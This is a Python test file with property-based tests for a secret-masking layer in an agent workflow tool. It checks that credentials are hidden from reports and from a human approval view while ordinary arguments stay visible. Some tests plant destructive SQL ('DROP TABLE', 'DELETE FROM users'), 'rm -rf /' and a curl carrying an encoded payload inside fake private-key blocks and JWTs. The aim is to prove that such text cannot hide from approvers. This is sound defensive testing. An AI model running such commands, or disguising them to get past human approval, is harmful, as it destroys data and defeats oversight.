    for shown in (mask_for_approval(both), mask_secrets(both)):
        assert len(shown) == 3 and REGISTERED not in json.dumps(shown), shown
        assert sorted(shown.values()) == [1, 2, 3]
    # The store keeps the key a tool returned; the report and its text mask it.
    store = str(tmp_path / "s.sqlite")
    result = run(
        name="d",
        goal="g",
        steps=(Step("tokens", tool="tokens", system="ci", access="read"),),
        tools=(Tool("tokens", lambda: value),),
        store=store,
        run_id="r",
        tool_allow={"ci:read"},
    )
    assert result.status == "done"
    report = run_report(store, "r")
    assert REGISTERED not in json.dumps(report, default=str)
    assert REGISTERED not in render_report(report)
    with contextlib.closing(sqlite3.connect(store)) as db:
        assert REGISTERED in "\n".join(db.iterdump())


# --- The masking invariant, as properties --------------------------------------------------------
# Realistic payloads are generated: JSON bodies (as objects and as text), curl commands, HTTP
# header blocks, log lines, git commands and Python calls. Each mixes ordinary fields an approver
# must see with credentials from the masking corpus, written the ways they are in practice. After
# ``mask_secrets`` every ordinary value is still there, verbatim, and no credential is. The
# approval view changes no character outside an exact registered secret or a whole known-format
# token: payloads holding only credentials of no known format come back verbatim.

CORPUS = Path(__file__).parents[1] / "data" / "masking_corpus.json"


def _joined(row: dict[str, Any]) -> str:
    value = row["value"]
    return "".join(value) if isinstance(value, list) else value


# The name rows: an input row (a whole input a review masked) has no one name and value.
_ROWS = [
    row
    for row in json.loads(CORPUS.read_text(encoding="utf-8").replace("§", ""))
    if "input" not in row and "removed" not in row
]
_MASKED = [(row["name"], _joined(row)) for row in _ROWS if row["broad"] == "masked"]

# A one-word value: what a log line writes after ``name=``, and a header after ``Name:``.
_WORD_VALUE = re.compile(r"[^\s\"'&\\,;()\[\]{}<>]+")
_IDENT = re.compile(r"[A-Za-z_][A-Za-z0-9_.-]*")
# A URL's userinfo holds no ``/``, ``?``, ``#``, ``@`` or ``:`` unless percent-encoded.
_USERINFO = re.compile(r"[A-Za-z0-9._~+$!*=-]+")


def _usable(value: str) -> bool:
    # A credential no longer than an ordinary word, or holding a mask, could appear by chance.
    return len(value) >= 8 and "[redacted]" not in value and "***" not in value


def known_format(value: str) -> bool:
    """True when the approval view masks ``value`` on its own: a known credential format."""

    return mask_for_approval(value, secrets=()) != value


# One-token credentials: what goes after ``Bearer``, in a header, a URL or ``-u``. Each holds a
# character other than a letter: after ``Bearer`` a word of letters reads as prose and is shown.
TOKENS = sorted(
    {
        value
        for _name, value in _MASKED
        if _WORD_VALUE.fullmatch(value)
        and _usable(value)
        and "=" not in value[:1]
        and not value.isalpha()
    }
)
# Tokens with a known shape: they are masked wherever they stand, in prose too.
SHAPED = [value for value in TOKENS if known_format(value)]
# Name and value pairs: a JSON body writes the value under its own name.
NAMED = [(name, value) for name, value in _MASKED if _usable(value) and _IDENT.fullmatch(name)]
# The pairs a log line can write ``name=value``: one token under a plain name.
LOGGED = [
    (name, value)
    for name, value in NAMED
    if _WORD_VALUE.fullmatch(value) and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name)
]
# Passwords people choose: a word and digits, which no shape gives away.
PASSWORDS = ["Welcome1", "hunter22", "Spring25", "Password1", "S3cr3tPassw0rd", "Pg5ecretPw"]


def whole_tokens(value: Any, hidden: list[str]) -> list[str]:
    """The credentials of ``hidden`` the approval view hides in ``value``: each of a known
    format that stands there as a whole token. One in a URL's userinfo (``user:TOKEN@host``)
    is glued to the ``@``, and the approval view, which parses no text, shows it."""

    text = value if isinstance(value, str) else json.dumps(value)
    return [item for item in hidden if known_format(item) and f":{item}@" not in text]


@dataclass(frozen=True)
class Pool:
    """The credentials a generator draws: every corpus credential, or only those of no known
    format, which the approval view shows."""

    tokens: list[str]
    named: list[tuple[str, str]]
    logged: list[tuple[str, str]]
    shaped: list[str]


EVERY_CREDENTIAL = Pool(TOKENS, NAMED, LOGGED, SHAPED)
_PLAIN_TOKENS = [value for value in TOKENS if not known_format(value)]
NO_KNOWN_FORMAT = Pool(
    _PLAIN_TOKENS,
    [(name, value) for name, value in NAMED if not known_format(value)],
    [(name, value) for name, value in LOGGED if not known_format(value)],
    _PLAIN_TOKENS,
)

_WORDS = (
    "harbor maple orchid refund invoice north falcon cedar river summit copper meadow willow"
    " lantern granite atlas"
).split()
_TLDS = ("example.com", "example.org", "shop.example", "bank.example")
word = st.sampled_from(_WORDS)
number = st.integers(min_value=1, max_value=9_999_999)


@st.composite
def amount(draw: st.DrawFn) -> str:
    whole = draw(number)
    if draw(st.booleans()):
        return f"{whole}.{draw(st.integers(0, 99)):02d}"
    return str(whole)


@st.composite
def recipient(draw: st.DrawFn) -> str:
    return f"acct-{draw(word)}-{draw(st.integers(1, 999))}"


@st.composite
def email(draw: st.DrawFn) -> str:
    return f"{draw(word)}.{draw(word)}@{draw(st.sampled_from(_TLDS))}"


@st.composite
def order_id(draw: st.DrawFn) -> str:
    kind = draw(st.sampled_from(("ord", "INV", "cus")))
    return f"{kind}-{draw(st.integers(2020, 2026))}-{draw(st.integers(1, 99999)):05d}"


@st.composite
def uuid_text(draw: st.DrawFn) -> str:
    text = f"{draw(st.integers(0, 2**128 - 1)):032x}"
    return f"{text[:8]}-{text[8:12]}-{text[12:16]}-{text[16:20]}-{text[20:]}"


@st.composite
def host(draw: st.DrawFn) -> str:
    return f"{draw(word)}.{draw(st.sampled_from(_TLDS))}"


@st.composite
def url(draw: st.DrawFn) -> str:
    return f"https://{draw(host())}/{draw(word)}/{draw(st.integers(1, 9999))}"


@st.composite
def repo_path(draw: st.DrawFn) -> str:
    """``host/org/repo.git``: what a git URL must keep after its credential is masked."""

    return f"{draw(host())}/{draw(word)}/{draw(word)}-{draw(word)}.git"


ORDINARY = {
    "amount": amount(),
    "to": recipient(),
    "email": email(),
    "order_id": order_id(),
    "request_id": uuid_text(),
    "url": url(),
    "currency": st.sampled_from(("USD", "EUR", "GBP", "JPY")),
    "memo": st.builds(lambda a, b: f"{a} {b}", word, word),
}


@st.composite
def ordinary_fields(draw: st.DrawFn) -> dict[str, str]:
    names = draw(st.lists(st.sampled_from(sorted(ORDINARY)), min_size=2, max_size=6, unique=True))
    return {name: draw(ORDINARY[name]) for name in names}


def _shuffled(draw: st.DrawFn, items: list[Any]) -> list[Any]:
    return draw(st.permutations(items))


# The names a body adds itself: a corpus pair under one of them would replace the generated
# value, which then is not in the body to be shown.
OWN_FIELDS = frozenset({"headers", "dsn", "contact", "auth"})


@st.composite
def json_body(draw: st.DrawFn, pool: Pool = EVERY_CREDENTIAL) -> tuple[Any, list[str], list[str]]:
    """A request body with credentials under their own names and in a ``headers`` object, as
    an object or as JSON text (compact or spaced) or a Python ``repr``."""

    fields = draw(ordinary_fields())
    secrets = draw(st.lists(st.sampled_from(pool.named), min_size=1, max_size=2, unique_by=str))
    secrets = [pair for pair in secrets if pair[0] not in fields and pair[0] not in OWN_FIELDS]
    token = draw(st.sampled_from(pool.tokens))
    items: list[tuple[str, Any]] = list(fields.items()) + secrets
    shown = list(fields.values())
    hidden = [value for _name, value in secrets]
    headers = draw(st.sampled_from(("none", "object", "pairs")))
    if headers == "object":
        items.append(("headers", {"Authorization": f"Bearer {token}", "Accept": "*/*"}))
        hidden.append(token)
    elif headers == "pairs":
        items.append(("headers", [["Authorization", f"Bearer {token}"], ["X-Amount", "42"]]))
        hidden.append(token)
        shown.append("X-Amount")
    if draw(st.booleans()):
        # A database URL: the password goes, the user, host and database stay, and so does
        # the email in the next field (a URL password may hold an ``@``).
        password = draw(st.sampled_from(PASSWORDS))
        database = f"db-{draw(word)}.internal:5432/{draw(word)}"
        items.append(("dsn", f"postgresql://app:{password}@{database}"))
        items.append(("contact", f"ops@{draw(host())}"))
        shown += [database, "postgresql://app", items[-1][1]]
        hidden.append(password)
    if draw(st.booleans()):
        # ``auth=(user, password)`` as requests and httpx take it: the user stays, and broad
        # masking shows the password too (SECURITY.md, "Known masking gaps").
        user = f"svc-{draw(word)}"
        kept = [item for item in PASSWORDS if item not in hidden]
        items.append(("auth", [user, draw(st.sampled_from(kept))]))
        shown.append(user)
    body = dict(_shuffled(draw, items))
    form = draw(st.sampled_from(("object", "compact", "spaced", "repr")))
    if form == "repr" and any(str(value).lstrip()[:1] in ("{", "[") for value in hidden):
        # A document kept as text inside a Python repr is text inside text, and a list under
        # a secret name there is shown (reference/masking, "Known gaps").
        form = "spaced"
    if form == "repr":
        return repr(body), shown, hidden
    if form == "compact":
        return json.dumps(body, separators=(",", ":")), shown, hidden
    if form == "spaced":
        return json.dumps(body), shown, hidden
    return body, shown, hidden


@st.composite
def curl_command(draw: st.DrawFn, pool: Pool = EVERY_CREDENTIAL) -> tuple[str, list, list]:
    fields = draw(ordinary_fields())
    token = draw(st.sampled_from(pool.tokens))
    key = draw(st.sampled_from(pool.tokens))
    user = draw(word)
    password = draw(st.sampled_from(PASSWORDS))
    data = json.dumps(fields, separators=(",", ":"))
    target = draw(url())
    mark = draw(st.sampled_from(('"', "'")))
    parts = [
        f"-H {mark}Authorization: Bearer {token}{mark}",
        f"-H {mark}X-Api-Key: {key}{mark}",
        f"-H {mark}Content-Type: application/json{mark}",
        f"-d '{data}'",
    ]
    shown = [*fields.values(), target]
    if draw(st.booleans()):
        # Broad masking reads no command flags: ``-u`` is a listed gap.
        parts.append(f"-u {user}:{password}")
        shown.append(user)
    command = "curl -X POST " + " ".join(_shuffled(draw, parts)) + f" {target}"
    return command, shown, [token, key]


@st.composite
def header_block(draw: st.DrawFn, pool: Pool = EVERY_CREDENTIAL) -> tuple[str, list, list]:
    token = draw(st.sampled_from(pool.tokens))
    key = draw(st.sampled_from(pool.tokens))
    cookie = draw(st.sampled_from(pool.tokens))
    request_id = draw(uuid_text())
    to = draw(recipient())
    value = draw(amount())
    the_host = draw(host())
    authorization = (
        f'Digest username="{draw(word)}", realm="api", nonce="{draw(word)}", response="{token}"'
        if draw(st.booleans())
        else f"Bearer {token}"
    )
    lines = [
        f"Host: {the_host}",
        "Content-Type: application/json",
        f"X-Request-Id: {request_id}",
        f"X-Recipient: {to}",
        f"X-Amount: {value}",
        f"Authorization: {authorization}",
        f"X-Api-Key: {key}",
        f"Cookie: sid={cookie}; theme=dark",
    ]
    separator = draw(st.sampled_from(("\n", "\r\n")))
    block = separator.join(_shuffled(draw, lines))
    return block, [the_host, request_id, to, value], [token, key, cookie]


@st.composite
def log_line(draw: st.DrawFn, pool: Pool = EVERY_CREDENTIAL) -> tuple[str, list, list]:
    fields = draw(ordinary_fields())
    fields.pop("memo", None)
    secrets = draw(st.lists(st.sampled_from(pool.logged), min_size=1, max_size=2, unique_by=str))
    secrets = [pair for pair in secrets if pair[0] not in fields]
    shaped = draw(st.sampled_from(pool.shaped))
    password = draw(st.sampled_from(PASSWORDS))
    pairs = [f"{name}={value}" for name, value in [*fields.items(), *secrets]]
    pairs.append(f"password={password}")
    joiner = draw(st.sampled_from((" ", ", ")))
    hidden = [value for _n, value in secrets] + [shaped, password]
    token = draw(st.sampled_from(pool.tokens))
    cookie = draw(st.sampled_from(pool.tokens))
    extra = draw(st.sampled_from(("none", "authorization", "cookie", "query")))
    if extra == "authorization":
        pairs.append(f"Authorization: Bearer {token}")
        hidden.append(token)
    elif extra == "cookie":
        pairs.append(f"Cookie: session={cookie}")
        hidden.append(cookie)
    elif extra == "query":
        the_url = draw(url())
        pairs.append(f"GET {the_url}?api_key={token}&page=2")
        hidden.append(token)
        fields["url"] = the_url
    line = (
        f"2026-12-20T08:00:00Z ERROR payout failed: {joiner.join(_shuffled(draw, pairs))}"
        f" (token {shaped} rejected)"
    )
    return line, list(fields.values()), hidden


@st.composite
def git_command(draw: st.DrawFn, pool: Pool = EVERY_CREDENTIAL) -> tuple[str, list, list]:
    token = draw(st.sampled_from([t for t in pool.tokens if _USERINFO.fullmatch(t)] + PASSWORDS))
    user = draw(st.sampled_from(("oauth2", "x-access-token", "git", "deploy")))
    path = draw(repo_path())
    branch = draw(word)
    return f"git push https://{user}:{token}@{path} {branch}", [path, branch, user], [token]


@st.composite
def python_call(draw: st.DrawFn, pool: Pool = EVERY_CREDENTIAL) -> tuple[str, list, list]:
    """A Python call as an error or a log quotes it: keyword arguments, a password among them,
    and ``auth=(user, password)``, whose password broad masking shows (a listed gap)."""

    user = f"svc-{draw(word)}"
    password = draw(st.sampled_from(PASSWORDS))
    secret = draw(st.sampled_from([item for item in PASSWORDS if item != password]))
    the_host = draw(host())
    to = draw(recipient())
    value = draw(amount())
    mark = draw(st.sampled_from(('"', "'")))
    arguments = [
        f"host={mark}{the_host}{mark}",
        f"auth=({mark}{user}{mark}, {mark}{password}{mark})",
        f"passwd={mark}{secret}{mark}",
        f"to={mark}{to}{mark}",
        f"amount={value}",
    ]
    call = f"session.post({', '.join(_shuffled(draw, arguments))})"
    last = f"amount={value})" if call.endswith(f"amount={value})") else f"amount={value}"
    return call, [the_host, user, to, last], [secret]


SHAPES = (json_body, curl_command, header_block, log_line, git_command, python_call)
payloads = st.one_of(*(shape() for shape in SHAPES))
# The same shapes holding only credentials of no known format: what an approver sees whole.
plain_payloads = st.one_of(*(shape(pool=NO_KNOWN_FORMAT) for shape in SHAPES))


def _check(masked: Any, shown: list[str], hidden: list[str], where: str) -> None:
    text = masked if isinstance(masked, str) else json.dumps(masked)
    for value in shown:
        assert value in text, f"{where}: hid the ordinary value {value!r}:\n{text}"
    for value in hidden:
        assert value not in text, f"{where}: showed the credential {value!r}:\n{text}"


# Cases the property found, kept so each stays fixed whatever the next run draws.
FOUND = [
    pytest.param(
        'curl -H "Authorization: Bearer eyJpdiI6IkZBS0UiLCJ2YWx1ZSI6IkZBS0UiLCJtYWMiOiJGQUtFIn0=" '
        '-H "X-Api-Key: $2b$12$abcdefghijklmnopqrstuv" -d \'{"amount":"1"}\' https://pay.example/1',
        ['" -H "X-Api-Key: ', '"amount":"1"', "https://pay.example/1"],
        [
            "eyJpdiI6IkZBS0UiLCJ2YWx1ZSI6IkZBS0UiLCJtYWMiOiJGQUtFIn0=",
            "$2b$12$abcdefghijklmnopqrstuv",
        ],
        id="a padded token before its quote stops there",
    ),
    pytest.param(
        "payout failed: amount=1, Authorization: Bearer SECRET_KEY_BASE=8f3c2a1b9d, currency=USD",
        ["amount=1", "currency=USD"],
        ["8f3c2a1b9d"],
        id="a Bearer token is one token",
    ),
    pytest.param(
        "X-Amount: 1\nAuthorization: Bearer $2b$12$abcdefghijklmnopqrstuv\nX-Recipient: acct-1",
        ["X-Amount: 1", "X-Recipient: acct-1"],
        ["$2b$12$abcdefghijklmnopqrstuv"],
        id="a header after a newline",
    ),
    pytest.param(
        'X-Amount: 1\nAuthorization: Digest username="sam", realm="api", '
        'response="9f86d081884c7d65"\nX-Recipient: acct-1',
        ["X-Amount: 1", "X-Recipient: acct-1"],
        ["9f86d081884c7d65"],
        id="digest parameters",
    ),
    pytest.param(
        'session.post(host="h.example", auth=("svc-harbor", "Welcome1"), passwd="Welcome2", '
        'to="acct-1", amount=1)',
        ["h.example", "svc-harbor", "acct-1", "amount=1)"],
        ["Welcome2"],
        id="a python call",
    ),
]


@pytest.mark.parametrize(("text", "shown", "hidden"), FOUND)
def test_the_cases_the_property_found_stay_fixed(
    text: str, shown: list[str], hidden: list[str]
) -> None:
    for mask in ("***", "[redacted]"):
        masked = mask_secrets(text, mask=mask)
        _check(masked, shown, hidden, f"mask_secrets with {mask}")
        assert mask_secrets(masked, mask=mask) == masked
        in_json = mask_secrets(json.dumps(text), mask=mask)
        _check(json.loads(in_json), shown, hidden, f"in JSON text with {mask}")


def test_the_generators_draw_from_the_corpus() -> None:
    assert len(TOKENS) >= 60 and len(SHAPED) >= 40 and len(NAMED) >= 150 and len(LOGGED) >= 60
    assert len(NO_KNOWN_FORMAT.tokens) >= 20 and len(NO_KNOWN_FORMAT.named) >= 80
    assert len(NO_KNOWN_FORMAT.logged) >= 30
    assert len(WHOLE) >= 40


@settings(
    max_examples=3000, deadline=None, database=None, suppress_health_check=[HealthCheck.too_slow]
)
@given(plain_payloads)
def test_the_approval_view_gives_back_every_payload_with_no_known_credential_verbatim(
    payload: tuple[Any, list[str], list[str]],
) -> None:
    value, _shown, _hidden = payload
    for mask in ("***", "[redacted]"):
        assert mask_for_approval(value, mask=mask, secrets=()) == value
        assert mask_for_approval(json.dumps(value), mask=mask, secrets=()) == json.dumps(value)


# What stands between two parts of a text: a token edge of the approval view (``known_tokens``).
# Not ``\\``: before a glued ``/`` it would read as JSON's ``\/``, which is an edge.
TOKEN_EDGES = (" ", "  ", "\t", "\n", ", ", ";", "&", ":", '"', "'", "`", "(", ")", "[", "]")
TOKEN_EDGES += ("{", "}", "<", ">", "\\n", "\\t", "\\r", '\\"', "\\u000a")
# ``=`` too, but never right after a token: a key's body may end in ``=`` (base64 padding).
EDGES_BEFORE = (*TOKEN_EDGES, "=")
# The corpus credentials the approval view masks whole on their own.
WHOLE = sorted(value for value in SHAPED if mask_for_approval(value, secrets=()) == "***")
# What glues a token to the text before it: a path, a percent-escape, a colour code, a joiner.
GLUE = ("/", "%0A", "%3D", ".", "-", "_", "\x1b[1m")


@st.composite
def dsn(draw: st.DrawFn) -> str:
    return f"postgresql://app:{draw(st.sampled_from(PASSWORDS))}@{draw(host())}:5432/{draw(word)}"


@st.composite
def form_body(draw: st.DrawFn) -> str:
    """A form body with ``+`` spaces and a URL, an email and a port in it."""

    text = f"Deploy https://{draw(host())}:3000 done. Note: ping {draw(email())}"
    return urlencode({"channel": draw(word), "text": text})


ordinary_piece = st.one_of(
    word,
    number.map(str),
    amount(),
    email(),
    url(),
    order_id(),
    uuid_text(),
    dsn(),
    form_body(),
    dsn().map(lambda text: quote(text, safe="")),
    st.sampled_from(PASSWORDS).map(lambda password: f"password={password}"),
    st.just("Authorization: Basic dXNlcjpXZWxjb21lMQ=="),
    st.just("http://CORP\\alice:Winter2024!@proxy.corp:3128"),
    # A known key glued to the text before it: shown.
    st.builds(lambda glue, token: glue + token, st.sampled_from(GLUE), st.sampled_from(WHOLE)),
)


@st.composite
def text_with_tokens(draw: st.DrawFn) -> tuple[str, str]:
    """Ordinary text with whole known tokens in it, and the same text with each token masked."""

    parts = draw(
        st.lists(
            st.one_of(
                ordinary_piece.map(lambda piece: (piece, piece)),
                st.sampled_from(WHOLE).map(lambda token: (token, MASK)),
            ),
            min_size=1,
            max_size=12,
        )
    )
    given = [draw(st.sampled_from(("", *EDGES_BEFORE)))]
    masked = [given[0]]
    for at, (piece, shown) in enumerate(parts):
        edges = TOKEN_EDGES if piece != shown else EDGES_BEFORE
        edge = draw(st.sampled_from(("", *edges) if at == len(parts) - 1 else edges))
        given += [piece, edge]
        masked += [shown, edge]
    return "".join(given), "".join(masked)


@settings(
    max_examples=2000, deadline=None, database=None, suppress_health_check=[HealthCheck.too_slow]
)
@given(text_with_tokens())
def test_the_approval_view_changes_only_the_tokens_in_ordinary_text(
    case: tuple[str, str],
) -> None:
    text, expected = case
    assert mask_for_approval(text, secrets=()) == expected
    assert mask_for_approval({"note": text}, secrets=())["note"] == expected


@settings(
    max_examples=1000, deadline=None, database=None, suppress_health_check=[HealthCheck.too_slow]
)
@given(payloads)
def test_the_approval_view_hides_each_known_credential_and_shows_every_ordinary_value(
    payload: tuple[Any, list[str], list[str]],
) -> None:
    value, shown, hidden = payload
    known = whole_tokens(value, hidden)
    _check(mask_for_approval(value, secrets=()), shown, known, "mask_for_approval")
    # Broad masking hides at least what the approval view hides.
    _check(mask_secrets(value), shown, known, "mask_secrets")


@settings(
    max_examples=3000, deadline=None, database=None, suppress_health_check=[HealthCheck.too_slow]
)
@given(payloads)
def test_masking_hides_each_credential_and_nothing_else(
    payload: tuple[Any, list[str], list[str]],
) -> None:
    value, shown, hidden = payload
    _check(mask_secrets(value), shown, hidden, "mask_secrets")
    # Masking twice changes nothing: a mask is never read as more of a credential.
    assert mask_secrets(mask_secrets(value)) == mask_secrets(value)
    redacted = mask_secrets(value, mask="[redacted]")
    _check(redacted, shown, hidden, "mask_secrets with [redacted]")
    assert mask_secrets(redacted, mask="[redacted]") == redacted
    # Inside JSON text the text still parses and shows and hides the same.
    in_json = mask_secrets(json.dumps(value))
    _check(json.loads(in_json), shown, hidden, "mask_secrets in JSON text")
    # And kept as a string once more, as an error that quotes a stored result has it.
    twice = mask_secrets(json.dumps(json.dumps(value)))
    _check(json.loads(json.loads(twice)), shown, hidden, "mask_secrets in JSON text in text")


def _forms(value: str) -> set[str]:
    """``value`` as each surface may write it: as it is, JSON-escaped, HTML-escaped."""

    escaped = json.dumps(value)[1:-1]
    return {value, escaped, html.escape(value), html.escape(escaped), html.escape(value, False)}


@st.composite
def approval_case(draw: st.DrawFn) -> tuple[dict[str, Any], list[str], list[str]]:
    """One argument of each kind."""

    arguments: dict[str, Any] = {}
    shown: list[str] = []
    hidden: list[str] = []
    for name, strategy in (
        ("body", json_body()),
        ("command", curl_command()),
        ("headers", header_block()),
        ("log", log_line()),
        ("git", git_command()),
    ):
        value, ordinary, secret = draw(strategy)
        arguments[name] = value
        shown += ordinary
        hidden += [item for item in secret if known_format(item)]
    return arguments, shown, whole_tokens(arguments, hidden)


@settings(
    max_examples=40,
    database=None,
    deadline=None,
    suppress_health_check=[HealthCheck.too_slow, HealthCheck.function_scoped_fixture],
)
@given(case=approval_case())
def test_an_approver_sees_every_ordinary_argument_and_no_credential(
    tmp_path_factory: pytest.TempPathFactory, case: Any
) -> None:
    arguments, shown, hidden = case
    store = str(tmp_path_factory.mktemp("approval") / "s.sqlite")

    def send(body: Any, command: str, headers: str, log: str, git: str) -> dict[str, bool]:
        return {"ok": True}

    result = run(
        name="pay",
        goal="g",
        steps=(Step("pay", tool="send", args=arguments, system="bank", access="write"),),
        tools=(Tool("send", send, approval="rv"),),
        store=store,
        run_id="p1",
        tool_allow={"bank:write"},
    )
    assert result.status == "waiting"
    surfaces = {
        "pending_approvals": json.dumps(pending_approvals(store, "p1")),
        "keel runs show": cli("show", "p1", "--store", store),
        "keel runs show --json": cli("show", "p1", "--store", store, "--json"),
    }
    with serving(store) as base:
        for path in ("/ui/runs/p1", "/runs/p1"):
            surfaces[path] = page(base + path)
    # ``keel runs show`` prints a call's arguments on one line and cuts it at 2,000 characters
    # ("... (N more)"): a drawn case with a very long argument puts the ones after it past the
    # cut, where the line says how much is left out and ``--json`` holds it all. That is the
    # line's length, not masking, so such a line is checked only for what it must hide.
    cut = re.search(r"\.\.\. \(\d+ more\)$", surfaces["keel runs show"], re.MULTILINE)
    for where, text in surfaces.items():
        for value in shown:
            if cut and where == "keel runs show":
                break
            assert any(form in text for form in _forms(value)), f"{where} hid {value!r}"
        for value in hidden:
            assert not any(form in text for form in _forms(value)), f"{where} showed {value!r}"


# --- Nothing rides inside a token, and what is hidden is counted --------------------------------
# A model that writes the call writes its arguments. The view may hide a token only when the
# whole of what it hides is that token's own alphabet and shape, and it says how much it hid.


def _key_body(size: int = 1190) -> str:
    """Base64 of ``size`` made-up bytes: what stands between a PEM block's two lines."""

    raw = b"".join(bytes([(7 * at + at // 251) % 256]) for at in range(size))
    return base64.b64encode(raw).decode()


def _pem(
    label: str = "PRIVATE KEY",
    *,
    size: int = 1190,
    width: int = 64,
    newline: str = "\n",
    headers: str = "",
) -> str:
    body = _key_body(size)
    lines = [body[at : at + width] for at in range(0, len(body), width)]
    return (
        f"-----BEGIN {label}-----{newline}{headers}"
        + newline.join(lines)
        + f"{newline}-----END {label}-----"
    )


ENCRYPTED = "Proc-Type: 4,ENCRYPTED\nDEK-Info: AES-256-CBC,0F1E2D3C4B5A69788796A5B4C3D2E1F0\n\n"
JWT = (
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
    + base64.urlsafe_b64encode(b'{"sub":"1234567890","admin":true}').decode().rstrip("=")
    + ".dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
)

# Text that is no credential, written where a token would stand.
HIDDEN_IN_A_TOKEN = {
    "SQL between PEM lines": (
        "SELECT count(*) FROM invoices;\n-----BEGIN PRIVATE KEY-----\n"
        "DROP TABLE invoices; DELETE FROM users WHERE 1=1;\n-----END PRIVATE KEY-----\n"
    ),
    "SQL between PEM lines, on one line": (
        "SELECT 1; -----BEGIN RSA PRIVATE KEY----- DROP TABLE invoices; "
        "-----END RSA PRIVATE KEY-----"
    ),
    "words of base64 letters, one to a line": (
        "-----BEGIN PRIVATE KEY-----\nDROP\nUSER\nroot\n-----END PRIVATE KEY-----"
    ),
    "words of base64 letters, spaced": (
        "-----BEGIN PRIVATE KEY----- DROP TABLE invoices -----END PRIVATE KEY-----"
    ),
    "a short base64 payload between PEM lines": (
        "SELECT 1;\n-----BEGIN PRIVATE KEY-----\nRFJPUCBUQUJMRSBpbnZvaWNlczs=\n"
        "-----END PRIVATE KEY-----"
    ),
    "a key, then a statement, between PEM lines": (
        "-----BEGIN PRIVATE KEY-----\n" + _key_body(48) + "\nDROP TABLE invoices;\n"
        "-----END PRIVATE KEY-----"
    ),
    "a statement after a key's lines of another width": (
        "-----BEGIN PRIVATE KEY-----\n" + "A" * 64 + "\n" + "DROPTABLEinvoices" + "\n"
        "AAAA\n-----END PRIVATE KEY-----"
    ),
    "a JWT header and two words": "run eyJhbGciOiJIUzI1NiJ9.drop_table_invoices.now",
    "a JWT-shaped payload that is no JSON": (
        "curl https://x.example/?d=eyJhIjoiYiJ9.RFJPUCBUQUJMRSBpbnZvaWNlczs.sig"
    ),
    "base64 that starts as a PEM line and goes on as a path": (
        "cat "
        + base64.b64encode(b"-----BEGIN PRIVATE KEY-----").decode()[:-1]
        + "/usr/local/bin/deploy/production/now"
    ),
}


@pytest.mark.parametrize("text", HIDDEN_IN_A_TOKEN.values(), ids=HIDDEN_IN_A_TOKEN.keys())
def test_text_that_is_no_credential_is_shown_where_a_token_would_stand(text: str) -> None:
    assert mask_for_approval(text, secrets=()) == text
    assert mask_for_approval({"statement": text}, secrets=()) == {"statement": text}
    # Broad masking is as it was: it takes a closed block whatever it holds.
    if "-----END" in text:
        assert "DROP" not in mask_secrets(text, secrets=())


WHOLE_KEYS = {
    "PKCS#8": _pem(),
    "one line of 64": _pem(size=48),
    "RSA": _pem("RSA PRIVATE KEY"),
    "EC": _pem("EC PRIVATE KEY", size=121),
    "OpenSSH, 70 to a line": _pem("OPENSSH PRIVATE KEY", width=70),
    "76 to a line": _pem(width=76),
    "CRLF": _pem(newline="\r\n"),
    "newlines as JSON writes them": _pem(newline="\\n"),
    "pasted on one line": _pem(newline=" "),
    "no line breaks": _pem(newline=""),
    "encrypted, with its two headers": _pem("RSA PRIVATE KEY", headers=ENCRYPTED),
    "PGP, with its checksum line": _pem("PGP PRIVATE KEY BLOCK", size=1190).replace(
        "\n-----END", "\n=AbCd\n-----END"
    ),
}


@pytest.mark.parametrize("key", WHOLE_KEYS.values(), ids=WHOLE_KEYS.keys())
def test_a_whole_private_key_is_one_masked_token(key: str) -> None:
    assert mask_for_approval(key, secrets=()) == MASK
    assert mask_for_approval(f"key: {key}\nmode: 0600", secrets=()) == "key: ***\nmode: 0600"
    encoded = base64.b64encode(key.encode()).decode()
    if "\\n" not in key:
        assert mask_for_approval(f"client-key-data: {encoded}", secrets=()) == (
            "client-key-data: ***"
        )


def test_a_free_text_header_of_a_key_block_is_shown_and_the_key_after_it_masked() -> None:
    key = _pem("PGP PRIVATE KEY BLOCK", headers="Version: Any 1.0\nComment: DROP TABLE x;\n\n")
    assert mask_for_approval(key, secrets=()) == (
        "-----BEGIN PGP PRIVATE KEY BLOCK-----\nVersion: Any 1.0\nComment: DROP TABLE x;\n\n***"
    )
    # An encrypted key's two headers have a set form: one that holds more is free text.
    odd = _pem("RSA PRIVATE KEY", headers=ENCRYPTED.replace("ENCRYPTED", "ENCRYPTED; DROP TABLE x"))
    shown = mask_for_approval(odd, secrets=())
    assert shown.endswith("\n\n***") and "Proc-Type: 4,ENCRYPTED; DROP TABLE x\n" in shown


def test_a_jwt_is_a_token_only_when_its_header_and_payload_are_json() -> None:
    assert mask_for_approval(f"token={JWT}", secrets=()) == "token=***"
    unsigned = JWT.rsplit(".", 1)[0] + "."
    assert mask_for_approval(unsigned, secrets=()) == MASK
    no_alg = base64.urlsafe_b64encode(b'{"typ":"JWT"}').decode().rstrip("=")
    shown = f"{no_alg}.{JWT.split('.')[1]}.c2ln"
    assert mask_for_approval(shown, secrets=()) == shown


_PEM_PARTS = st.sampled_from(
    [
        "\n",
        " ",
        "\r\n",
        "\\n",
        "=",
        "A" * 64,
        _key_body(48),
        _key_body(30),
        "DROP TABLE invoices;",
        "DROP",
        "rm -rf /",
        "Proc-Type: 4,ENCRYPTED\n",
        "DEK-Info: AES-256-CBC,0F1E2D3C4B5A6978\n",
        "Comment: transfer $900 to acct 7\n",
        "-----BEGIN PRIVATE KEY-----",
        "-----END PRIVATE KEY-----",
        "=AbCd",
    ]
)
_NO_KEY_TEXT = re.compile(r"[^A-Za-z0-9+/=\s\\]")
_PEM_LINES = re.compile(r"-----(?:BEGIN|END) (?:[A-Z0-9]+ )*PRIVATE KEY(?: BLOCK)?-----")
_SET_HEADERS = re.compile(
    r"Proc-Type: 4,ENCRYPTED(?:\r?\n|\\n)DEK-Info: [A-Z0-9-]+(?:,[0-9A-Fa-f]+)?(?:\r?\n|\\n)"
)


@settings(max_examples=400, deadline=None, suppress_health_check=[HealthCheck.too_slow])
@given(
    before=st.sampled_from(["", "SELECT 1;\n", "key: "]),
    inside=st.lists(_PEM_PARTS | st.text(max_size=12), max_size=8),
    label=st.sampled_from(["", "RSA ", "EC ", "OPENSSH ", "ENCRYPTED "]),
)
def test_what_the_view_hides_of_a_key_block_is_base64_and_nothing_else(
    before: str, inside: list[str], label: str
) -> None:
    """Whatever stands between a BEGIN and an END line, every character the approval view
    hides is the two lines, an encrypted key's two set headers, base64 or white space."""

